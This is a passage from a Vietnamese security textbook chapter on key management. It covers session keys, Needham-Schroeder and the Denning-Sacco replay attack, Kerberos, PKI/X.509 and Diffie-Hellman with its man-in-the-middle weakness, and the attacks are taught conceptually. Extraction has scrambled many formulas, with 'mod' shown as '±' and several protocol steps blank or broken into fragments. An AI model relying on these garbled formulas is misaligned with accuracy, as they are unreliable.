Giả sử A và B là hai bên của một quan hệ liên lạc mật. Giả sử A có thể sử dụng một khóa kT để chuyển tin bí mật cho B. Một cách tổng quát, khóa kT này có thể là một khóa đối xứng chia sẻ chung giữa A và B nhưng cũng có thể là khóa công khai của B.
Nếu A là một người dùng amateur (chưa chuyên nghiệp, “non tay”), có thể A sẽ nghĩ rằng dùng khóa kT này là đủ để mã hóa mọi thông tin muốn chuyển cho B. Thực tế làm như vậy là chưa an toàn.
Trên thực tế, để đảm bảo an toàn, người dùng chuyên nghiệp A và B sẽ thường xuyên thay đổi khóa mã mật trong quá trình liên lạc. Mỗi phiên liên lạc lại sử dụng một khóa riêng, và vì thế sẽ gọi là khóa phiên. Hết phiên liên lạc, khóa phiên cũ sẽ hủy, vào phiên mới lại tạo khóa phiên mới.
Việc tạo ra khóa phiên mới đương nhiên là dễ dàng, nhờ sử dụng khóa kT ban đầu. Ví dụ, để A có thể gửi văn bản m đến B với một khóa phiên tạo riêng cho phiên liên lạc này, có thể kết hợp cả hai việc (tạo khóa phiên và gửi tin mật) trong một bước như sau:
A → B: {m} ks
|| { ks
} kT
Như vậy khi nhận được, B sẽ lần lượt giải mã phần thứ hai để nhận được khóa phiên ks
, rồi dùng nó để giải mã phần thứ nhất để thu được văn bản m.
Việc tạo khóa phiên có căn cứ chính là để tránh khả năng kẻ tấn công có thể tiếp xúc được với quá nhiều văn bản mật được mã hóa bởi cùng một khóa mật. Điều đó xảy ra sẽ tạo cơ hội cho kẻ địch có ít nhiều khả năng tấn công khi hệ mật mã (đối xứng) không thật sự mạnh. Ngoài ra kẻ địch cũng có thể đoán biết nội dung thông tin bên trong ít nhiều thông qua thống kê, bởi vì nếu thông tin bản rõ lặp đi lặp lại (như trong một số trường hợp đặc biệt) thì bản mã cũng sẽ lặp đi lặp lại, sẽ bị để ý và dò đoán được.
Ví dụ 5.1: Nếu Alice và Bob chỉ gửi lặp đi lặp lại các thông điệp “BUY” hoặc
“SELL”. Eve có thể tính trước {“BUY” } ZB và { “SELL” } ZB
. Dựa vào các bản mã
nghe trộm, Eve có thể dễ dàng đoán được nội dung các thông điệp đơn giản như thế này.


## Trang 112
<a id="p112"></a>

Cơ sở An toàn Thông tin – 2014
111 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
5.1.2 Trao chuyển xác lập khóa đối xứng sử dụng người trung gian tin cậy
Như đã biết, khi giao dịch dữ liệu lớn, khóa phiên được sử dụng thường là khóa đối xứng để đảm bảo tốc độ xử lý. Việc xác lập khóa đối xứng là nan giải khi hai bên chưa từng có quan hệ và các thông tin chung. Nhớ rằng kênh truyền tin giữa hai bên là công cộng và bất cứ thông tin nào truyền qua lại giữa 2 bên đều có thể bị kẻ tấn công nghe trôm. Ngoài ra các thuật toán giao thức mà hai bên sử dụng cũng không thể giả thiết là bí mật (luật Kirchoff). Ví vậy nếu tuyệt đối hai bên chưa có cơ sở gì chung, trực tiếp hay gián tiếp, thì việc xác lập khoa đối xứng chung trên cơ sở trao chuyển thông tin trực tuyến dường như là bất khả thi.
Một trong những cơ sở chung có thể có giữa các bên cần thiết lập khóa là việc đã có quan hệ có từ trước với một bên thứ ba. Giao thức sử dụng tiếp cận loại này thường được gọi là sử dụng bên thứ ba tin cậy. Cụ thể là hai bên Alice và Bob đã thiết lập quan hệ (tức là đã xác lập được khóa đối xứng bí mật riêng) cùng với Cathy, một người thứ ba. Alice và Cathy đã chia sẻ khóa đối xứng KAC
, con Bob và Cathy chia sẻ
khóa đối xứng KBC
. Trên cơ sở đó, Cathy sẽ giúp đỡ như một cầu nối để Alice và Bob có thể xác lập được khóa đối xứng bí mật KAB
. Bên thứ ba này phải là một người (hoặc máy chủ trung tâm) tin cậy, có uy tín cao, vô tư giúp đỡ các bên; thông thường đây là một trung tâm dịch vụ hoạt động có giấy phép và số lượng các bên đăng ký dịch vụ
(như A, hay B) có thể rất lớn. Sau đây chúng ta sẽ nghiên cứu một thuật toán kinh điển thực hiện nhiệm vụ xác lập khóa đối xứng sử dụng bên thứ ba tin cậy, giao thức
Needham-Schroeder.
Trước khi giới thiệu giao thức đầy đủ, chúng ta hãy xem xét một phác thảo tiền đề đơn giản, một giao thức chỉ có 3 bước, thể hiện khá đầy đủ thủ tục trao chuyển và xác lập thông tin khóa.
A → C: {Yêu cầu tạo khóa phiên để liên lạc với Bob}
C → A: {kS
}kAC
||{kS
}kBC
A → B: {kS
}kBC
Trong giao thức này, khóa phiên sẽ được tạo ra (sinh ngẫu nhiên) bởi trung gian
C rồi chuyển lại dần đến cả A và B. Vì A đang liên lạc trực tiếp với C nên ngoài việc chuyển bản mã hóa khóa phiên bằng khóa kAC
, để A mở được và lấy được khóa phiên,
C chuyển lại cho A cả bản mã hóa khóa phiên bằng khóa kBC
, rồi A chuyển lại cho B
trong bước tiếp theo để B có thể mở và lấy khóa phiên ks
. Có thể so sánh hình ảnh là ở
bước 2, C sẽ tạo ra hai cái hộp có khóa thích hợp để một dành cho A mở được còn một dành cho B mở.
Câu hỏi 5.2. Tại sao nên tránh việc để C liên lạc trực tiếp với B?
Câu hỏi 5.3 Thử đóng vai trò của một kẻ tấn công và thử đề xuất các phương án để lấy cắp thông tin hoặc gây trở ngại, thiệt hại cho các bên tham gia.


## Trang 113
<a id="p113"></a>

Cơ sở An toàn Thông tin – 2014
112 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
1) Bạn có cách nào lấy được khóa phiên hay không?
2) Bạn có cách nào làm hai bên hiểu nhầm nhau?
3) Bạn có cách nào bắt một bên nào đó hiểu nhầm và làm những việc không nên làm?
Gợi ý: Replay attack
Giao thức 3 bước đơn giản nêu trên có một khuyết điểm lớn: Các bên không thể xác thực được lẫn nhau, nghĩa là khi một bên X nhận 1 thông điệp nói là từ Y thì X không thể xác minh được có đúng thông điệp do Y chuyển trực tiếp tới hay do một kẻ giả mạo Y chuyển tới. Vì vậy kẻ tấn công mặc dù chưa thể lấy được thông tin mật mà các bên chuyển cho nhau, nhưng có thể làm cho các bên chấp nhận và xử lý thông tin cũ (phát lại), dẫn tới xử lý thừa có thể gây thiệt hại nghiêm trọng.
Sau đây ta sẽ xem xét giao thức Needham-Shroeder đầy đủ 5 bước sẽ giải quyết được vấn đề trên.
1. A→ C: Alice|| Bob|| r1
2. C→ A: {Alice || Bob || r1
|| ks
|| {Alice || ks
} kBC
} kAC
3. A→ B: {Alice || ks
} kBC
4. B→ A: {r2
}ks
5. A→ B: {r2
- 1} ks
Trong bước hai, C sẽ tạo hai “cái hộp” lồng nhau, một hôp con nằm trong một hộp to. Hộp to là toàn bộ thông điệp, khóa bởi khóa kAC
, để A có thể mở được. Tuy
nhiên khi A mở hộp này thì sẽ thấy có một hộp con khóa bởi kBC
, chỉ dành cho B, vì
vậy A sẽ chuyển tiếp hộp này cho B ở bước 3. Ngoài ra các giá trị ngẫu nhiên r1
, r2
được sử dụng nhằm tạo ra một cơ chế thách thức –đáp ứng cho phép các bên có thể xác thực lẫn nhau. Chẳng hạn giá trị r2 cho phép B thách thức thể hiện được là mình có nắm khóa phiên ks
. Dễ thấy nếu A chỉ đơn thuần nghe trộm và phát lại các thông báo cũ thì không thể vượt qua thách thức này vì các giá trị sinh ngẫu nhiên sẽ không bao giờ lặp lại.
5.1.3 Sự cố mất khóa phiên cũ và giải pháp phòng vệ
Denning và Sacco nêu lên một vấn đề. Nếu bạn làm mất khóa phiên cũ thì một kẻ tấn công nham hiểm có thể lợi dụng để mạo danh bạn thành công. Lưu ý rằng một khi đã hết một phiên liên lạc thì theo qui định khóa phiên sử dụng cho phiên đó sẽ không được phép dùng nữa, nhưng một số người lại hiểu là khóa phiên này không thể dùng được nữa. Vì vậy có những người dùng chủ quan lơ là, không hủy khóa phiên cũ, mà sơ suất để lọt giấy tờ ghi chép vào tay người khác. Tuy nhiên, nếu một kẻ tấn công nham hiểm “nhặt” được khóa phiên cũ thì rất dễ để y có thể bố trí thành công một cuộc


## Trang 114
<a id="p114"></a>

Cơ sở An toàn Thông tin – 2014
113 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội tấn công mạo danh A, người để “rơi” khóa phiên cũ. Trước hết, E, kẻ tấn công nham hiểm, đã nghe trộm và sao chép mọi liên lạc giữa A và B, vì vậy E có thể phát lại thông điệp thứ ba của giao thức Needham-Schroeder mà A đã gửi B trong phiên liên lạc khởi tạo khóa phiên ks mà A đã để lộ cho E. Sau đó E dễ dàng sử dụng ks
, để trả lời thách
thức của B:
E → B: { Alice || ks
} kBC
B → E: { r2
} ks
E → B: { r2
-1} ks
Để chống lại tấn công đặc biệt này, Denning và Sacco đã đề xuất việc cải tiến giao thức Needham-Schroeder với sự sử dụng của nhãn thời gian (timestamp) để hạn chế khả năng nghe trôm và phát lại của kẻ địch:
1. A→ C: Alice|| Bob|| r1
2. C→ A: {Alice || Bob || r1
|| ks
|| {Alice || T || ks
} kBC
} kAC
3. A→ B: {Alice || T || ks
} kBC
4. B→ A: {r2
}ks
5. A→ B: {r2
- 1} ks
Ở bước hai, khi tạo ra chiếc “hộp bên trong”, Cathy sẽ đưa vào đó một nhãn chi tiết của thời gian hiện thời theo đồng hồ của Cathy. Ở bước ba, khi Bob nhận và mở hộp này sẽ lấy được nhãn thời gian này và tiến hành so sánh với thời gian hiện tại của mình. Nếu như sự chênh lệch là vượt quá một ngưỡng cho phép, B sẽ coi như thông điệp của A là một tấn công phát lại và không chấp nhận tiếp tục giao dịch nữa.
★
5.1.4. Giao thức Kerberos
Giao thức xác thực Kerberos được đề xuất và phát triển bởi đại học MIT từ những năm 80 của thế kỷ trước. Mặc dù mục đích đặt ra là xây dựng cơ chế xác thức cho các ứng dụng client-server trên mạng công cộng như Internet, giao thức Kerberos đồng thời cung cấp cơ chế sinh khóa phiên để đảm bảo an toàn cho các kệnh mật, sử dụng mật mã khóa đối xứng, sau khi bước xác thực đã thực hiện xong. Mặc dù là một giao thức (hay bộ giao thức) phức tạp, Kerberos phát triển từ sơ đồ cơ bản Needham-
Schroeder (NS), tức là sử dụng người thứ ba tin cậy trong môi trường mã hóa đối xứng.
Kerberos đã được phát triển qua nhiều giai đoạn (từ version 1 đến 5 hiện nay), và đã được sử dụng để xây dựng các cơ chế xác thực trong rất nhiều hệ điều hành phổ biến, chẳng hạn như Windows 2000 và nhiều hệ điều hành tựa Unix (trong đó có Linux).
Lưu ý rằng bản thân giao thức NS cũng đã hàm chứa thủ tục xác thực của các bên bên trong nó. Chẳng hạn như Alice xác thực được Cathy (thông qua biến ngẫu nhiên r1
) và Bob xác thực được Alice (thông qua biến ngẫu nhiên r2
). Chính những


## Trang 115
<a id="p115"></a>

Cơ sở An toàn Thông tin – 2014
114 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội hành vi xác thực này được coi như những nhân tố cơ bản để xây dựng nên những pha xác thực phức tạp trong Kerberos. Hơn nữa cũng dựa trên NS, mà Kerberos thực hiện việc cung cấp khóa phiên cho mỗi kênh mật được tạo ra giữa các bên đầu cuối.
Có thể hiểu tương đối khái quát về giao thức Kerberos như sau: Trong một môi trường mạng đa máy chủ với nhiều máy chủ dịch vụ S1
, S2
, …, Sn
, người ta muốn xây
dựng một cơ chế để người dùng có thể đăng nhập vào hệ thống này một lần (sử dụng cơ chế tài khoản và mật khẩu thông thường) nhưng sau đó có thể kết nối an toàn và bảo mật đến từng dịch dụ Si
, mỗi lần sẽ được tạo một kênh mật riêng với một khóa phiên làm việc độc lập. Trung tâm của cơ chế xác thực này là việc sử dụng một máy chủ đặc biệt, máy chủ xác thực AS (authentication server), đóng vai trò trung gian giống như
Cathy trong giao thức NS. Trong mô hình này ta có một Alice (người sử dụng) nhưng, tuy nhiên, lại có nhiều Bob (các máy chủ Si
). Máy chủ AS sẽ giữ vai trò bắc cầu, vừa cung cấp thủ tục xác thực người dùng (Alice) vừa hỗ trợ Alice xác thực và kết nối bảo mật với Bob (Si
). Để đảm bảo thủ tục xác thực trực tiếp với người dùng (khai báo tên tài khoản và mật khẩu) chỉ diễn ra một lần, Kerberos đưa ra cơ chế cấp phát vé và giới thiệu sử dụng khái niệm máy chủ cấp phát vé (Ticket Granting Server – TGS). Sau khi đã xác thực được Alice, máy chủ AS sẽ cấp cho Alice một vé xác thực để Alice có thể sử dụng nó mà giao dịch với TGS (người sẽ cấp phát vé để vào mỗi cửa dịch vụ cụ thể
Si
). Alice có thể sử dụng vé này, TA,TGS
, nhiều lần để giao dịch với TGS. Bản chất của vé này là cung cấp khóa phiên để Alice có sử dụng để trả lời được thách thức của TGS khi A kết nối với TGS. Có thể liên hệ vé TA,TGS như là “hộp” bên trong được Cathy
(AS) cung cấp cho A ở bước thứ hai của giao thức NS. Có thể nói việc xác thực và thiết lập kênh truyền mật giữa Alice và máy chủ TGS là một hiện thực hóa của giao thức NS. Bên trung gian Cathy chính là máy chủ xác thực AS ở đây.
Mục đích chính của Alice không phải là kết nối với TGS mà là kết nối với mỗi dịch vụ Si khi có yêu cầu cụ thể: Alice kết nối với TGS chỉ để nêu yêu cầu xin vé để kết nối với một S=Si cụ thể. Khi đó TGS sẽ cấp cho Alice một vé TA,s để có thể đáp ứng thành công thách thức của S khi kết nối. Tương tự như trên, đây cũng là một pha khác mà về bản chất, cũng hiện thực hóa sơ đồ giao thức NS, với khóa phiên kA,S nằm trong vé TA,S do TGS (giữ vai trò Cathy, người trung gian tin cậy) cấp cho.
Qua mô tả khái quát trên, ta có thể thấy Kerberos bao gồm nhiều pha xác thực và kết nối trong nhiều giai đoạn, nhưng về bản chất là khá giống nhau, cùng hiện thực hóa sơ đồ giao thức NS, trong đó vai trò Cathy liên tục thay đổi, lúc đầu là AS và sau này là TGS. Bản thân việc cấp phát vé chính là cấp phát khóa phiên mới, vừa dùng để trả lời thách thức (xác thực) vừa dùng để tạo kênh liên lạc mật sau đó.
Mô tả đầy đủ của giao thức Kerberos thể xem tại sách tham khảo [Bishop] cũng như nguồn Wikipedia hoặc trang web thông tin chính thức tại MIT
(http://web.mit.edu/kerberos/).


## Trang 116
<a id="p116"></a>

Cơ sở An toàn Thông tin – 2014
115 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
★
5.1.5 Vấn đề sinh khóa
Khóa phải được tạo ra sao cho kẻ địch không thể đoán nổi. Ta cần tạo khóa như một lựa chọn ngẫu nhiên trong một tập hợp các giá trị cho trước. Giả sử như độ dài khóa được qui định là 64bit. Việc sinh khóa sẽ là hoàn hảo nếu ta có thể thực hiện phép chọn ngẫu nhiên một trong số 264 giá trị (từ 0 đến 264-1): kẻ địch chẳng có chút đầu mối nào vì tất cả các khả năng chọn khóa đều như nhau, khả năng đoán được của kẻ thù là gần như bằng 0. Tuy nhiên bài toán sinh khóa lại không đơn giản vì vấn đề sinh số ngẫu nhiên lại không thể thực hiện trong máy tính số (thậm chí dù chỉ là mô phỏng việc tung 1 con xúc sắc có 6 mặt số thôi). Nói đúng ra các thuật toán sinh số ngẫu nhiên mà ta có được trong thế giới máy tính số hiện nay chỉ là thuật toán sinh số giả ngẫu nhiên.
Vậy thực chất, sinh số ngẫu nhiên là gì? Một chuỗi số n1
, n2
, … được gọi là sinh
ngẫu nhiên (randomly generated) nếu như với mọi giá trị k, một người quan sát dù có khả năng tính toán mạnh đến đâu cũng không thể đoán trước được giá trị của nk dù trước đó đã quan sát được tất cả các giá trị n1
, n2
, … nk-1
. Trong thực tế, các chuối số
ngẫu nhiên thực sự chỉ có thể được tạo ra trên cơ sở ứng dụng một hiện tượng của thế giới vật lý, ví dụ:
- Các xung ngẫu nhiên (random pulses)
- Các hiện tường điện từ (electromagnetic)
- Đặc tính vật lý của các môi trường tính toán (ví dụ độ trễ của đĩa từ - disk latency)
- Ambient background noise
Mặc dù không tồn tại cơ chế sinh số ngẫu nhiên trong thế giới số, vẫn có các chương trình máy tính vấn cung cấp cho ta các số giả ngẫu nhiên (pseudo-random numbers). Đó là cơ chế sinh số giả ngẫu nhiên mật mã (cryptographically pseudorandom numbers), được thiết kế thông qua các thuật toán đặc biệt, có khả năng mô phỏng chuỗi số ngẫu nhiên thật (tức là có các tính chất bề mặt giống như chuỗi ngẫu nhiên thật, mặc dù việc sinh ra là hoàn toàn xác định nhờ vào các thuật toán).
5.2 DÙNG PKC ĐỂ TRAO CHUYỂN KHOÁ BÍ MẬT
Một ứng dụng quan trọng của PKC chính là để tạo cơ sở cho việc xác lập và trao chuyển khoá cho SKC (hệ khoá đối xứng bí mật): PKC được dùng để thiết lập các thông tin chia sẻ chung giữa hai bên truyền tin mật đối xứng, như khóa bí mật, vector khởi đầu. Tiếp cận này sử dụng PKC này cần dựa trên giả thiết là hai bên, A và B, đã có một cách nào đó để biết được khóa công khai của nhau (việc tưởng như đơn giản vì khóa công khai có nghĩa là không trao chuyển một cách bí mật). Khi đó A có thể chủ động tạo khóa phiên ks (sinh số giả ngẫu nhiên) và chuyển qua cho B như sau:
A → B: { { Alice || ks
} dA
} eB


## Trang 117
<a id="p117"></a>

Cơ sở An toàn Thông tin – 2014
116 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Rõ ràng B có thể sử dụng khóa bí mật của mình và khóa công khai của A để mở thông điệp và thu nhận được khóa phiên ks
. Bất kỳ kẻ nghe trôm Eve nào đó cũng
không thể mở ra để lấy trộm. Định danh của Alice ở bên trong giúp B xác thực được thông báo này là do chính Alice tạo ra.
Tuy nhiên, phương pháp đơn giản này cũng có một chỗ yếu là E có thể sử dụng tấn công phát lại để hướng B tới việc sử dụng một khóa phiên cũ, từ đó E có thể phát lại tiếp các thông báo cũ của A, gây xử lý thiệt hại tại B. Vì vậy cần có cơ chế cải tiến để chống lại replay attack. Sau đó lại hai cách giải quyết cũng khá đơn giản.
5.2.1 Phương án thứ nhất
Giả sử A muốn thiết lập một khoá phiên đối xứng với B.
i) A và B tìm lấy khoá công khai của nhau ii) A tạo ra một khoá bí mật ks và vector khởi đầu IV iii) Alice tạo ra một bản ghi gồm khoá ks
, vector IV, tên của Alice, nhãn thời gian và một số tuần tự (sequence number), rồi mã hoá bản ghi này với khoá công khai của Bob và gửi cho Bob
X= [K, IV, A‟s ID, timestamp, seq. no.]
A→ B: Y =
Những thông tin thêm vào này (A‟s ID, timestamp, seq. no.) dùng để giúp xác thực Alice với Bob và qua đó chống lại replay attack: thông qua việc so sánh nhãn thời gian với thời gian hiện tại, Bob có thể dễ dàng xác định một cuộc liên lạc kiểu trên là hợp lệ hay là một tấn công phát lại.
5.2.2 Phương án thứ hai: phương án bắt tay ba bước Needham-
Schroeder
A và B cũng có thể xác nhận được sự có mặt của nhau trong thời gian thật thông qua 3 bước sau:
i) A→ B:
ii) B → A:
iii) A → B:
Ở đây RA
, RB
là các số ngẫu nhiên do A, B tạo ra còn IDA là các thông tin định danh cho A.
Ta có thể thấy rằng sau bước 2, A đã có thể xác mình được rằng đúng phía bên kia đang là B (vì chỉ có như thế thì mới giải mã được và trả về ngay số ngẫu nhiên RB
,
kẻ dùng replay attack không thể thoả mãn được yêu cầu, tức là cũng phát lại về đúng các số ngẫu nhiên).
)
(X
E
B
Z
)
,
(
A
A
Z
ID
R
E
B
)
,
(
B
A
Z
R
R
E
A
)
(
B
Z
R
E
A


## Trang 118
<a id="p118"></a>

Cơ sở An toàn Thông tin – 2014
117 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tương tự, sau bước 3, B đã có thể kiểm tra được rằng đúng phía bên kia đang là
A. Tóm lại, bằng cách đó, A và B đã có thể xác thực sự có mặt của nhau tại cùng thời điểm (thời gian thực) và sau đó A chỉ việc gửi khoá phiên sang cho B: A → B:
.
Từ đầu đến giờ ta đã giả thiết là hai bên A và B có thể lấy được khóa công khai của nhau nhờ một cách nào đó. Tuy nhiên việc chuyển khóa công khai cho nhau không hề đơn giản vì có thể bị kẻ xấu tấn công và đánh tráo khóa. Ngay cả khi ta đưa ra một cơ chế sử dụng một trung tâm lưu trữ và cung cấp thông tin khóa công khai của mọi người, kẻ địch cũng vẫn có thể tấn công theo kiểu the-man-in-the-middle để đánh tráo khóa công khai.
Phần tiếp theo sau đây sẽ cho thấy giải pháp cho vấn đề trên thông qua cơ chế cấp phát chứng chỉ khóa công khai.
5.3 HẠ TẦNG KHÓA MẬT MÃ CÔNG KHAI (PUBLIC KEY
INFRASTRUCTURE)
Sở dĩ khóa dù là công khai cũng không thể trao chuyển đơn giản như ta tưởng vì nó có thể bị đánh tráo, và nếu ta dùng nhầm khóa (Alice thay vì dùng khóa của Bob lại dùng của Eve, do đó mọi tin chuyển cho Bob sẽ bị Eve nghe trộm như trong sơ đồ tấn công the-man-in-the-middle ở trên). Sở dĩ khóa có thể bị đánh tráo là vì ta chưa thể xác thực được khóa đó có phải chắc chắn của chủ nhân đó hay không. Vì vậy phải có một cơ chế gắn, buộc (binding) mỗi chuỗi khóa số cùng với chuỗi ID của người chủ sao cho không thể tách rời; khi đó đánh tráo sẽ không thể xảy ra. Cơ chế gắn chặt này đương nhiên không phải là cơ chế vật lý mà thông qua chữ ký điện tử của một trung tâm phát hành có thẩm quyền (giống như chứng minh thư cá nhân sử dụng con dấu của sở công an).
Tóm lại việc tạo ra khóa công khai không đơn giản là một lựa chọn cá nhân, mà cần đăng ký khóa công khai đã tạo cho một cơ quan phát hành thẩm quyền (Certificate
Authority – CA), qua đó một chứng chỉ khóa công khai được phát hành, gắn chặt các thông tin khóa và thông tin người sở hữu. Từ đó khóa công khai mới có thể sử dụng rộng rãi, trao đổi với người khác, mà không sợ bị tấn công đánh tráo. Khi Alice muốn sử dụng khóa công khai của Bob, Alice cần lấy được chứng chỉ khóa công khai này, thẩm định chữ ký của cơ quan phát hành, nếu đúng thì mới thực sự sử dụng.
5.3.1 Khuyến nghị về một cơ chế chứng thực của ISO (ISO
Authentication Framework - X.509)
Chứng chỉ khóa công khai không chỉ chứa các thông tin cơ bản đã nêu mà còn nhiều thông tin khác liên quan đến chế độ sử dụng (các thông tin về các thuật toán mật mã liên quan) và thời hạn. ISO đã đưa ra khuyến nghị sử dụng chuẩn X.509 , một chuẩn cấu trúc của chứng chỉ khóa công khai (PK certificate):
))
(
( K
D
E
A
B
z
Z


## Trang 119
<a id="p119"></a>

Cơ sở An toàn Thông tin – 2014
118 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Version
Serial Number: số giấy chứng nhận do người phát hành, CA đặt ra để phân biệt và lưu trữ các certificate.
Algorithm identifier: thông số về thuật toán mà người phát hành dùng để sinh chữ ký
- Algorithm: tên thuật toán
- Parameters: các tham số thuật toán
Issuer: Người phát hành ra giấy chứng nhận này (certificate)
Subject: người được chứng nhận
Interval of validity: thời hạn sử dụng hợp lệ
Subject‟s public key: Về khoá công khai của người được chứng nhận
- Algorithm: Thuật toán PKC sử dụng với khoá công khai này
- Parameters: Các tham số cho thuật toán
- Public key: Khoá công khai
Signature: chữ ký của người phát hành


![is-textbook trang 119](../assets/is-textbook/p0119.webp)


## Trang 120
<a id="p120"></a>

Cơ sở An toàn Thông tin – 2014
119 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
5.3.2 Vấn đề thẩm định chứng chỉ khóa công khai
Nếu Alice muốn truyền tin với Bob, cô ta sẽ sử dụng chứng chỉ (certificate) CB của Bob. Nếu Alice và Bob đăng ký với cùng một cơ quan CA (certificate authority) thì Alice sẽ lấy ngay được khoá công khai của CA và chứng chỉ của Bob; từ đó dùng khoá PK của CA để kiểm tra chứng chỉ CB
. Nếu Alice và Bob thuộc về các CA khác nhau thì khi đó Alice cần biết đường dẫn (certificate path) đến CA của Bob trên cây phân cấp các CA (certificate tree).
Trên cây certificate này, mỗi CA đều có chứa hai certificate chứng nhận cho hai cơ quan CA ở ngay trên nó và dưới nó. Dođó nó cho phép Alice lần lượt truy nhập và kiểm định chuỗi chữ ký như sau:
- kiểm tra khoá PK của CAC
bằng khoá PK của CAA
.
- kiểm tra khoá PK của CAD
bằng khoá PK của CAC
.
- kiểm tra khoá PK của CAE
bằng khoá PK của CAD
.
CA
E
CA
D
CA
C
CA
B
CA
A
Alice
Bob


![is-textbook trang 120](../assets/is-textbook/p0120.webp)


## Trang 121
<a id="p121"></a>

Cơ sở An toàn Thông tin – 2014
120 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
★
5.4 GIAO THỨC THỐNG NHẤT KHOÁ DIFFIE-HELLMAN
Phần này giới thiệu về Diffie-Hellman, giao thức phổ biến trong các sản phẩm tầng bảo mật (ví dụ như SSL/TLS). Giao thức này cho phép hai bên A và B có thể xác lập khóa chung mà không cần bên thứ ba tin cậy. Tuy nhiên có thể thấy cơ sở toán học của giao thức đặc biệt này khá giống với các giao thức khóa công khai đã nghiên cứu.
Vì vậy, phần nào đó cách tiếp cận này có thể xem là tương tự với cách tiếp cận sử dụng
PKC (phần 2) dù không tường minh.
A và B thống nhất chọn một số nguyên tố p, một phần tử nguyên thuỷ (primitive element) α, tức là:
{α0, α1, α2, ..., αp-1} = {1,2,3 ..., p-1}
1. A chọn một số ngẫu nhiên XA
, 1≤ XA
≤p. B chọn một số ngẫu nhiên XB
, 1≤ XB
≤p.
A giữ bí mật XA;
B giữ bí mật XB
2. A tính: YA
= ±p và B tính: YB
= ±p
A → B: YA
B → A: YB
.
3. A tính:
B tính:
Như vậy ta thấy hai bên A và B trao đổi hai giá trị luỹ thừa của α, (với bậc XA và XB
) từ đó hai bên đều cùng tính được cùng một số K cũng là luỹ thừa của α với bậc bằng tích XA
XB
. Vì XA,
XB
là được giữ bí mật và không truyền đi nên K cũng là bí mật, tức là hai bên có thể thống nhất chọn số K chung này làm khoá bí mật chung.
Kẻ thù chỉ có thể nghe trộm được YA
,YB
truyền qua mạng, để tính được K nó
cần phải biết XA
,XB
. Dựa vào YA
tìm XA
là khó: Độ an toàn của hệ thống quyết định bởi tính khó của bài toán tính logarit rời rạc.
Ví dụ 5.8: Sau đây là một ví dụ minh hoạ cụ thể cho giao thức trao chuyển khoá
Diffie-Hellman
Chọn p=11, α=2.
A → B: Y = α3 = 8±11
B → A: Y‟ = α7 = 7±11
A tính: K = Y‟3 =73 = 2±11
B tính: K = Y3 =87 = 2±11
A
X
α B
X
α
p
p
Y
K B
A
A
B
A
X
X
X
X
X
B
±
=
=
±
= α
α )
(
)
(
p
p
Y
K B
A
B
A
B
X
X
X
X
X
A
±
=
=
±
= α
α )
(
)
(


## Trang 122
<a id="p122"></a>

Cơ sở An toàn Thông tin – 2014
121 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Thật ra giao thức này về bản chất cũng giống như sơ đồ sử dụng PKC để trao chuyển khóa bí mật đối xứng. Ở đây ta có thể xem như XA và XB là các khóa bí mật riêng của A và B, còn YA và YB là các khóa công khai cần trao đổi. Chính vì vậy giao thức DH cũng sẽ có điểm yếu cố hữu như của sơ đồ sử dụng PKC nói chung: nó là không an toàn đối với tấn công man-in-the-middle (người ngồi giữa thao túng).
Trong phép tấn công này, kẻ địch C lẻn vào ngồi vào vị trí giữa A và B (vì tất nhiên A và B cách mặt nhau trên mạng) và đóng giả mỗi bên (đóng giả làm A đối với
B, và đóng giả là B đối với A) để thiết lập khoá chung giữa A và C, B và C. Trong khi đó A và B cứ tưởng là mình đang thiết lập khoá chung giữa A và B với nhau. Kết cục
A và B hoá ra nói chuyện với C chứ không phải là nói chuyện với nhau. Cụ thể như sau:
A → C:
C → A:
Như vậy có thể thấy A và C cùng tính được
C → B:
B → C:
Cả B và C cùng tính được
Như vậy A cứ tưởng là mình đã thiết lập đựoc khoá chung là với B mà thực ra là với C, cũng như B cứ tưởng là mình đã thiết lập được khoá chung là với A mà thực ra là với C. C sẽ chơi trò đóng giả như sau: Khi nào A nói một câu với B, bằng cách mã theo thì tất nhiên câu nói đó không đến tai B mà lại đến tai C, C sẽ dùng khoá để giải mã rồi lại dùng để mã lại và gửi lên cho B. Như vậy câu nói của
A cho B vẫn đến tai B nhưng C nghe trộm mất. Ngược lại từ B về A cũng vậy. Hai bên
A và B cứ tưởng đang nói truyện “thầm” vào tai nhau, kỳ tình C nghe được hết mà hơn nữa chính C đã gửi câu nói của người này đến tai người kia.
a
α
1
c
α
1
ac
α
2
c
α
b
α
2
ac
α
1
ac
α
2
ac
α
1
ac
α
1
ac
α 2
ac
α


## Trang 123
<a id="p123"></a>

Cơ sở An toàn Thông tin – 2014
122 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Trong các giao thức thống nhất khóa SKC giữa hai bên A và B có sử dụng trung gian C, tại sao nên tránh việc để C liên lạc trực tiếp với B?
2. Hãy liên hệ việc sử dụng khóa phiên với mô hình tấn công đã học trong chương 1
3. Trong giao thức Needham-Schroeder, hãy giải thích
a) Ý nghĩa của việc sử dụng giá trị ngẫu nhiên r1
.
b) Bên B có thể xác thực được sự tồn tại đúng của A bằng giá trị ngẫu nhiên r2
. Vậy A có thể xác thực được B hay không?
c) Có cần thiết phải có tất cả các bên phải xác thực lẫn nhau hay không?
4. Phân tích vấn đề mà Denning-Sacco đưa ra trong xây dựng giao thức trao chuyển khóa có bên thứ ba tin cậy. Giải pháp cho vấn đề này là thế nào? Có điểm yếu nào tồn tại hay không?
5. Vấn đề đồng bộ đồng hồ: sự chênh giờ giữa các đồng hồ của B và C có thể xảy ra. Hãy phân tích tình huống cụ thể và cho biết khả năng cải tiến để giải quyết triệt để.
6. Phân biệt vai trò của Authentication server và Ticket-Granting Server trong hệ thống Kerberos
7. Hãy phân tích chi tiết hệ thống Kerberos để thấy được hình ảnh của giao thức Needham-Schroeder (được áp dụng vào). Nêu rõ vai trò cụ thể của các bên (ai đóng vai trò A,B và C trong NS)? Giao thức NS được áp dụng mấy lần trong sơ đồ cơ bản Kerberos.
